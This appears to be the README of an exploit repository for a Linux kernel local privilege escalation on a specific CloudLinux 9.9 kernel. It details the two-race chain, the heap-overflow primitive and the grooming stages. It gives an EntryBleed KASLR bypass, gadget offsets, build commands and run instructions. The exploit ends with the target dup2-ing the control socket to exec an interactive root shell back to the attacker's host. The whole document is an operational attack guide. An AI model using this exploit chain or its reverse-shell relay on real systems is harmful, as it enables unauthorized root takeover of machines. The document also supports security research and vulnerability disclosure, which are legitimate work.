# AtzmaitKizuna — Linux kernel LPE via dual-stack socket ops + shutdown/listen backlog race (CloudLinux 9.9)

A two-party local privilege-escalation exploit for **CloudLinux 9.9**
(`5.14.0-741.22.1.el9_9.x86_64`), combining two upstream TCP fixes:

* `a970e67a3d50` — *tcp: restore IPv6 operations when reconnecting a reused dual-stack socket*
* `5fa1d7b4f529` — *tcp: Don't queue skb to listener's backlog* (CVE-2026-157637)

* **Target side needs no privileges**: a plain user process, no root, no userns, no extra module loading, no capabilities,
  no special mounts. It only uses ordinary syscalls: sockets, `getsockname`, `shutdown`/`listen`,
  SysV message queues, pipes, `fcntl` and `sched_setaffinity`.
* **Attacker side** needs raw sockets and `TCP_REPAIR`, so it runs as root on a separate host
  (the attacker's machine).
* **KASLR** is defeated on the target with the **EntryBleed** prefetch side channel, or skipped by
  supplying the slide from the attacker's `attacker.conf`.
* **No hardcoded kernel addresses**: every gadget/symbol is an offset relative to `_stext`, and can
  be overridden at build time.
* On success the target gets real root (`uid=euid=0`) and relays a root shell back to the attacker's
  terminal over the control connection.
* **Notice**: This chain won't work on Kernels that have the patch for Use-After-Rebirth vulnerabilities, it broke the chain at CVE-2026-157637. To avoid this block we need to only use `a970e67a3d50` for a stack write primitive, but I found no way to leak the canary.

---

## Chain at a glance

```
target (plain user, CPU 0)                     attacker (root host)
  │                                                │
  ├─ AF_UNIX abstract socket spray ×3000 (kmalloc-96)
  ├─ TCP_REPAIR connect ─────── INIT ────────────►│ SYN flood + TCP_REPAIR → syncookie / ISN
  │◄────────────── OK seq ack cookie ─────────────┤
  ├─ reused dual-stack IPv6 socket keeps IPv4 icsk_af_ops
  ├─ racer: shutdown() + listen() loop ─ FLOOD ──►│ raw IPv6 ACKs (softirq on another CPU)
  │                                                │  IPv6 routing + dest-opts headers → fake IPv4 options
  ├─ IPv6 skb reaches tcp_v4_do_rcv() → __ip_options_echo() OOB write (H-64 bytes)
  ├─ Stage 1: overwrite neighbour unix_address → getsockname() over-read, find the next hole
  ├─ Stage 2: msg_msg heap-address leak (m_list pointers)
  ├─ Stage 3: pipe_buffer leak (page pointer + ops) → cross-check KASLR base
  └─ Stage 4: overwrite pipe_buffer.ops → confirm() → pivot → ROP
       commit_creds(&init_cred) → swapgs_restore_regs… → iret → win() (uid=0)
       win(): dup2(ctl, 0/1/2) → /bin/sh -i → attacker's terminal
```

---

## The bug: two kernel races

### 1. Stale IPv4 `icsk_af_ops` after reusing a dual-stack socket (`a970e67a3d50`)

The target first connects an IPv6 socket to an IPv4-mapped address (`::ffff:10.10.0.2`), then
disconnects with `AF_UNSPEC` and reuses the socket as a native IPv6 listener. During this the
socket's `icsk_af_ops` may still point at the IPv4 operations table.

As a result, an skb that was parsed as IPv6 (with IPv6 headers already processed) is handed to
`tcp_v4_do_rcv()` when `release_sock()` drains the backlog.

### 2. shutdown/listen race queues an skb into the listener backlog (`5fa1d7b4f529`)

The target's racer thread loops on CPU 0:

```text
shutdown(listener, SHUT_RDWR);
listen(listener, 1);
```

The attacker's packets arrive in softirq on another CPU. When the skb's listener lookup races with
shutdown/listen, the skb ends up on the listener backlog and is later processed by the stale
`tcp_v4_do_rcv()` inside `listen()`'s `release_sock()`.

---

## Type confusion → OOB write primitive

When the IPv6 skb is interpreted by the IPv4 handler, `TCP_SKB_CB(skb)->header.h4.opt` overlays the
original IPv6 `inet6_skb_parm` layout. The attacker crafts the IPv6 routing header and destination
options header so that a fake IPv4 options block appears:

```text
optlen = 48
rr     = 48
nhoff  = 48
```

While processing the IPv4 source-route echo, `__ip_options_echo()` copies from the skb according to
the routing header's `hdrlen`, which the attacker controls (up to 255 bytes). The target then
allocates:

```text
kmalloc(32 + 48) = 80 bytes -> kmalloc-96 cache
```

The echo destination is `dopt + 32`, leaving only 64 bytes of legitimate space, so copying `H`
bytes produces:

```text
H - 64 bytes of linear heap overflow
```

Stage 1 uses `H=100` (36 bytes past the object); stage 4 uses `H=160` (96 bytes).

---

## Four stages

### Stage 1 — find and rewrite a neighbouring `unix_address`

1. Allocate ~3000 AF_UNIX abstract sockets to build a stable kmalloc-96 region.
2. Allocate `fresh=64` more objects.
3. Allocate `fill=42` filler objects.
4. Close the last socket of the fresh batch, leaving one kmalloc-96 hole.
5. Trigger the OOB path so the `ip_options_data` kmalloc-96 allocation lands in that hole.
6. The `H=100` echo overwrites the physically adjacent `unix_address`.

The overwritten fields include the neighbour's `refcnt`, `len` and abstract name. The target then
calls `getsockname()` on every AF_UNIX socket; the corrupted object's `len` is now 120, so the
kernel copies the neighbouring object's contents back to user space. This yields:

* a sane small `refcnt` for the neighbour, so a later `close()` actually frees it;
* the index of the target socket (`t2idx`) read out of the over-read name, used to create the next hole.

### Stage 2 — `msg_msg` heap-address leak

Close the socket found in stage 1 to free a kmalloc-96 slot. Send three messages to one SysV queue:

* **A**: 48-byte mtext, `msg_msg` total size in kmalloc-96.
* **B**: 48-byte mtext, lands in the kmalloc-96 hole.
* **C**: 256-byte mtext, `msg_msg` total size in kmalloc-512.

Use the 120-byte `getsockname()` over-read again to read B's `m_list`:

* `m_list.next` points to C, leaking C's kernel address `caddr`;
* `m_list.prev` points to A, confirming where B landed.

### Stage 3 — `pipe_buffer` over B, leaking page and ops

After receiving and freeing A and B, create a pipe and set:

```text
fcntl(pipe_write_fd, F_SETPIPE_SZ, 8192)
```

The `pipe_buffer` array is now 80 bytes and lands in kmalloc-96. Writing 1 byte turns the slot that
used to hold B into a live `pipe_buffer`. The `getsockname()` over-read then gives:

* a valid page pointer;
* `offset=0`, `len=1`;
* `ops` pointing at `anon_pipe_buf_ops`.

This provides both a valid kernel page address and a kernel-text address, so the KASLR base can be
cross-checked.

### Stage 4 — hijack the `pipe_buffer` control flow

Close the AF_UNIX socket damaged in stage 1 to free the kmalloc-96 object it occupied. Trigger the
OOB write again, this time with `H=160`, overwriting the `pipe_buffer` now sitting in B's slot:

* `pipe_buffer.len = 1`;
* `pipe_buffer.ops = caddr + 48`, pointing at a fake `pipe_buf_operations` in C's mtext;
* ROP arguments placed in the following area.

C's mtext doubles as the fake object and the ROP data area:

* offset 0: `ops->confirm` points at a kernel pivot gadget;
* following qwords: `pop rdi; ret`, `init_cred`, `commit_creds`, `pop rsp; ret`,
  `swapgs_restore_regs_and_return_to_usermode`, and the `pt_regs` frame.

A `read()` on the pipe calls `pipe_buf_confirm()` → `ops->confirm`. The pivot gadget moves the stack
into C's kernel-heap data and runs:

```text
commit_creds(&init_cred)
```

It then returns to user-space `win()` through a full `pt_regs` frame and the `swapgs`/`iret` path.
The target process now has `uid=euid=0`.

---

## KASLR: attacker override vs. target EntryBleed

```text
target argv[6] slide != 0        -> use the target's slide (source=target)
else attacker.conf slide != 0    -> use the attacker's slide (source=attacker)
else                             -> target runs EntryBleed (source=entrybleed votes=N)
```

EntryBleed works as follows:

1. One `getpid()` syscall brings the kernel entry text page into cache/TLB.
2. Time candidate addresses with `prefetchnta`.
3. Scan `0xffffffff80000000..0xffffffffc0000000` in 2 MiB steps.
4. Take 64 samples per candidate and use the median to smooth interrupt spikes.
5. Vote for up to 15 rounds; stop once a candidate has 4 votes.
6. Compute the slide from the entry page's fixed offset (`OFF_ENTRY_PAGE`) from `_stext`.

The target logs `source=target`, `source=attacker` or `source=entrybleed votes=N` accordingly.

---

## Tested on

| Item | Value |
|---|---|
| Hypervisor | QEMU VM |
| Target OS | CloudLinux 9.9 |
| Kernel | `5.14.0-741.22.1.el9_9.x86_64` |
| Arch | x86_64 |
| KASLR | on (EntryBleed or attacker-supplied slide) |
| SMEP / SMAP | both on |
| PTI | on |
| Target process | plain user `researcher`, uid 1000, no userns, no capabilities |
| Attacker host | Debian 13, root (raw socket + `TCP_REPAIR`) |
| Network | host tap `10.10.0.1` / `fd00:aaaa::1` ↔ VM `10.10.0.2` / `fd00:aaaa::2` |

The bug logic exists since the 4.18 series; the offset constants in this repository are for the
kernel above only.

---

## Build

```bash
make            # static musl build -> build/target_rs, build/attacker_rs, build/attacker.conf
make check      # verify: static linkage, size, sha256, no AVX/IFUNC, EntryBleed instructions
make target     # target side only
make attacker   # attacker side only
make clean
```

`build/attacker.conf` must sit next to `build/attacker_rs` (`make` copies it there).

Current build artifacts:

| Binary | Size | sha256 |
|---|---|---|
| `build/target_rs` | 541,488 bytes | `18dc8cbcc401e5da206f5884512c2e68614ddc6296c09a2492a021bd571290af` |
| `build/attacker_rs` | 570,192 bytes | `3acfa2ca67c67edc5ff890bd400df2a60c5195e43f03f5fb4044773957f50741` |

Both binaries are statically linked `x86_64-unknown-linux-musl` builds with `-C strip=symbols` and no
AVX/IFUNC dispatch variants; the target side contains `prefetchnta` / `rdtscp` for EntryBleed.

---

## From running it to a root shell

Topology:

```text
attacker host: 10.10.0.1 / fd00:aaaa::1
target VM:     10.10.0.2 / fd00:aaaa::2
```

1. Edit `build/attacker.conf` as needed (see the configuration table below).
2. On the attacker host (root), start the attacker side:

```bash
cd build
./attacker_rs
```

3. On the target machine (plain user), start the target side. It connects to the attacker's control
   port first (default 60000):

```bash
./target_rs 10.10.0.1 10.10.0.2 49100 49101 60000 0
```

   Arguments: `<attacker IPv4> <target IPv4> <victim_port> <client_port> [ctl_port] [slide]`.
   `ctl_port` defaults to 60000; `slide` 0 means "use the attacker's slide, or EntryBleed if that is
   also 0".
4. The attacker prints `[attacker] target connected. press Enter to start...`; press Enter.
   Only connections from `local4` (the target IPv4 in `attacker.conf`) are accepted.
5. On success the target's `win()` prints `WIN uid=0 euid=0`, the attacker switches to raw relay and
   the terminal becomes a root shell on the target. The relay is a bare socket, not a PTY; end it
   with `exit` or Ctrl-D.

What happens, in order:

1. `[target] connected 10.10.0.1:60000 waiting for attacker`
2. `[target] slide=... source=entrybleed votes=N` (or `source=attacker` / `source=target`)
3. `[target] params: ...`, `[target] sockets=3000`
4. `INIT` → attacker floods SYN and builds the `TCP_REPAIR` connection → `OK seq ack cookie`
5. `FLOOD` (stage 1) → `[target] CORRUPT sock=...`, `neigh ref=... len=... good=1`
6. `landed=1 ... qaddr=...`, `C sent=... caddr=...`, `STAGE3 page=... ops=...`
7. `FLOOD` (stage 4, 96-byte payload) → `read()` on the pipe → `WIN uid=0 euid=0` → root shell

Cross-host networking notes:

* `syn_src` must be an address the target can route back through the tap; the official config uses
  `10.10.0.1`.
* Keep the SYN flood running while the `TCP_REPAIR` connection is established, so that connection
  gets a real syncookie instead of a random ISN.
* After `connect()`, read the real local port with `getsockname()`; retries with a different port
  still match the cookie.
* The raw ACK satisfies both the IPv6 pseudo-header and the forged IPv4 pseudo-header checksums.
* Use `ack_us` to rate-limit ACKs; dense repeated ACKs can trigger a reset panic.
* On the lab VM, put tap RX RPS on CPU 1 and the target racer on CPU 0 so shutdown/listen truly races
  with packet reception.

---

## Offsets (relative to `_stext`, `5.14.0-741.22.1.el9_9.x86_64`)

| Symbol / gadget | Offset | Env override | Notes |
|---|---|---|---|
| `entry_SYSCALL_64` page | `+0x0e00000` | `OFF_ENTRY_PAGE` | EntryBleed: fixed offset of the mapped 2 MiB slot |
| stack pivot (`ops->confirm`) | `+0x09c8ca9` | `OFF_PIVOT` | `confirm` of the fake `pipe_buf_operations` |
| `swapgs_restore_regs_and_return_to_usermode` | `+0x0e010c1` | `OFF_PIVOT2` | second qword of the fake ops, KPTI return path |
| `pop rdi; ret` | `+0x00a0e10` | `OFF_POP_RDI` | |
| `init_cred` | `+0x1e5bae0` | `OFF_INIT_CRED` | static `.data`, refcount-safe |
| `commit_creds` | `+0x0153580` | `OFF_COMMIT_CREDS` | |
| `pop rsp; ret` | `+0x0008408` | `OFF_POP_RSP` | pivots back to the `pt_regs` frame in C's mtext |

Every offset can be overridden at build time (empty means the built-in default in `src/target.rs`):

```bash
make OFF_COMMIT_CREDS=0xd39d0 OFF_INIT_CRED=0x1a5ba00
```

Derive them from your own `vmlinux`:

```bash
nm /usr/lib/debug/boot/vmlinux-$(uname -r) | \
  grep -E ' (_stext|commit_creds|init_cred|swapgs_restore_regs_and_return_to_usermode|entry_SYSCALL_64)$'
```

Offset = symbol address − `_stext`. The two gadgets must be located by byte pattern in `.text`.

---

## Configuration (`src/attacker.conf` → `build/attacker.conf`)

| Key | Meaning |
|---|---|
| `local4` | target IPv4 |
| `src4` | attacker IPv4 |
| `local6` | target IPv6 |
| `syn_src` | source IPv4 for the SYN flood |
| `ctl_port` | control / root-shell relay TCP port (must match the target's `[ctl_port]`, default 60000) |
| `victim_port` | target listener port |
| `client_port` | preferred source port of the `TCP_REPAIR` connection |
| `nsocks` | initial AF_UNIX spray count |
| `fresh` | objects allocated before the hole |
| `fill` | filler objects after the hole |
| `stage1_h` | stage-1 routing header length, default 100 |
| `stage1_ms` | stage-1 FLOOD duration |
| `stage4_h` | stage-4 routing header length, default 160 |
| `stage4_ms` | stage-4 FLOOD duration |
| `ack_us` | microsecond delay after each raw ACK |
| `slide` | 0 = target runs EntryBleed; non-zero = use this slide |

`syn_n`, `syn_refresh_ms`, `syn_refresh_n` and `syn_mode` can also be set in the config.

---

## Root shell relay

After escalation, `win()` does:

1. Log `WIN uid=0 euid=0`.
2. `setuid(0)`.
3. `dup2` the connected control socket onto fds 0, 1, 2.
4. `exec /bin/sh -i`.

When the attacker sees `WIN`, it stops parsing the control protocol and relays stdin → socket and
socket → stdout, so the terminal running `attacker_rs` becomes a root shell on the target.

---

## Known limitations

* Constants (gadget and symbol offsets) target the CloudLinux 9 kernel above; use `OFF_*` overrides
  for other kernels.
* Stage 1 is a narrow race and neighbour-object quality is probabilistic; on a miss or `BADNEIGH` the
  target re-executes itself (`reexec`). A reset panic is still possible with the current config; in
  that case reboot the target VM and retry.
* Cross-host exploitation needs packet reception and the target racer on different CPUs. Lab VMs need
  RPS configured; real shared hosts usually get concurrency from NIC RSS/RPS, but verify per target.
* The attacker needs raw socket and `TCP_REPAIR` privileges; the target only needs plain-user
  privileges.
* The root shell is relayed over a bare socket with no PTY: no job control or line editing, `sh -i`
  may print tty warnings, and Ctrl-C hits the attacker's local process rather than the target shell.
  End the session with `exit` or Ctrl-D.
* The attacker is single-session: after `WIN` it enters shell relay, and exits when the shell ends.

---

## References

* Upstream fix (dual-stack socket ops) — `a970e67a3d50`, *tcp: restore IPv6 operations when reconnecting a reused dual-stack socket*
* Upstream fix (listener backlog) — `5fa1d7b4f529`, *tcp: Don't queue skb to listener's backlog* (CVE-2026-157637)
* EntryBleed (KASLR break under KPTI) — <https://arxiv.org/abs/2112.10095>

## License

MIT — see [LICENSE](LICENSE).

## Disclaimer

For security research and authorized testing only. Kernel exploitation can panic the target; use an
isolated lab environment for cross-host runs.
